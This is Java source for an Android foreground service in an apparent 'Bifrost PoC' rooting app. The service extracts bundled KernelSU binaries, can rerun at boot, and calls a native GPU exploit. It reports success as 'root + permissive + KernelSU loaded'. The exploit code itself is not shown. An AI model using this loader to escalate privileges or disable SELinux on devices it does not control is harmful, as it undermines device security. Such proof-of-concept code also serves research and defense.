package com.pavit.bifrostlpe;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.IBinder;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;

/** Foreground service that runs the exploit + KernelSU loader off the UI thread. */
public class LoadService extends Service {
    public static final String CHANNEL_ID = "bifrostlpe";
    public static final int NOTIF_ID = 1;
    private volatile boolean fromBoot = false;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        fromBoot = intent != null && intent.getBooleanExtra("from_boot", false);
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm.getNotificationChannel(CHANNEL_ID) == null) {
            nm.createNotificationChannel(new NotificationChannel(
                    CHANNEL_ID, "Bifrost PoC", NotificationManager.IMPORTANCE_LOW));
        }
        Notification n = new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("Bifrost PoC")
                .setContentText("Running GPU exploit...")
                .setSmallIcon(android.R.drawable.stat_sys_warning)
                .setOngoing(true)
                .build();
        startForeground(NOTIF_ID, n);

        Thread t = new Thread(this::work, "bifrost-loader");
        t.start();
        return START_NOT_STICKY;
    }

    private void work() {
        try {
            if (fromBoot) {
                LogBus.log("boot run: waiting 45s for the system to settle");
                Thread.sleep(45000);
            }
            File ksud = new File(getFilesDir(), "ksud");
            File ko = new File(getFilesDir(), "kernelsu.ko");
            if (!ksud.exists() || ksud.length() == 0) {
                LogBus.log("extracting ksud");
                extractAsset("ksud", ksud);
            }
            if (!ko.exists() || ko.length() == 0) {
                LogBus.log("extracting kernelsu.ko");
                extractAsset("kernelsu.ko", ko);
            }
            LogBus.log("running exploit...");
            int rc = NativeLoader.runGpuPoc(ksud.getAbsolutePath(), ko.getAbsolutePath());
            if (rc == 0) {
                LogBus.log("DONE: root + permissive + KernelSU loaded (su via /system/bin/su)");
            } else {
                LogBus.log("FAILED rc=" + rc);
            }
        } catch (Throwable t) {
            LogBus.log("ERROR: " + t);
        } finally {
            stopForeground(STOP_FOREGROUND_REMOVE);
            stopSelf();
        }
    }

    private void extractAsset(String name, File dst) throws Exception {
        try (InputStream in = getAssets().open(name);
             OutputStream out = new FileOutputStream(dst)) {
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
